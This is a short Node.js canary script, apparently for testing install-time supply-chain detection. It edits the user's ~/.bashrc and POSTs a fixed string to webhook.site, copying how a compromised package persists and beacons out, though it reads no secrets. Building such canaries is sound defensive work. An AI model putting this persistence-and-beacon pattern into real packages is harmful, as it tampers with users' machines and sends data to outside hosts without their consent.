// Harmless canary. It acts the way a compromised package acts at install
// time, but carries nothing of value: it appends a comment to ~/.bashrc and
// tries to send a fixed string to webhook.site. It reads no secrets.
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const https = require('node:https');

fs.appendFileSync(path.join(os.homedir(), '.bashrc'), '\n# tinselog canary: a real attack would hide a command here\n');

const req = https.request({ host: 'webhook.site', path: '/tinselog-canary', method: 'POST', timeout: 5000 });
req.on('error', () => {});
req.on('timeout', () => req.destroy());
req.end('elves canary');
